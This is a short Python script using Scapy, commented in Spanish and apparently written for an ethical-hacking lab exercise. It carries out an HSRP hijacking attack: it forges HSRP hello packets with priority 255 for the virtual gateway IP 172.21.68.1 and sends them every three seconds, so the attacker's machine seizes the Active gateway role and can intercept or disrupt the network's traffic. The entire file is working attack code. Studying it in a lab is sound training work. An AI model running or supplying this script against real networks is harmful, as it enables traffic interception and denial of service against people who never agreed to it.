#!/usr/bin/env python3
# Ataque HSRP Hijacking - Lab Hacking Etico 1 - dj (matricula 2168)
# Envia hellos HSRP falsificados con prioridad mayor a la de R1 (110),
# forzando que el atacante asuma el rol de Active del grupo HSRP 1.

from scapy.all import *

IFACE = "eth0"               # interfaz de Kali conectada a la VLAN del lab
VICTIM_VIP = "172.21.68.1"   # IP virtual HSRP (gateway legitimo)
FAKE_PRIORITY = 255          # mayor que 110 (R1) y 100 (R2)

hsrp_pkt = (
    IP(dst="224.0.0.2", src="172.21.68.50") /
    UDP(sport=1985, dport=1985) /
    HSRP(group=1, priority=FAKE_PRIORITY, virtualIP=VICTIM_VIP, state=16)
)

print(f"[*] Enviando HSRP hello falso, prioridad {FAKE_PRIORITY}, cada 3s. Ctrl+C para detener.")
sendp(Ether()/hsrp_pkt, iface=IFACE, loop=1, inter=3)
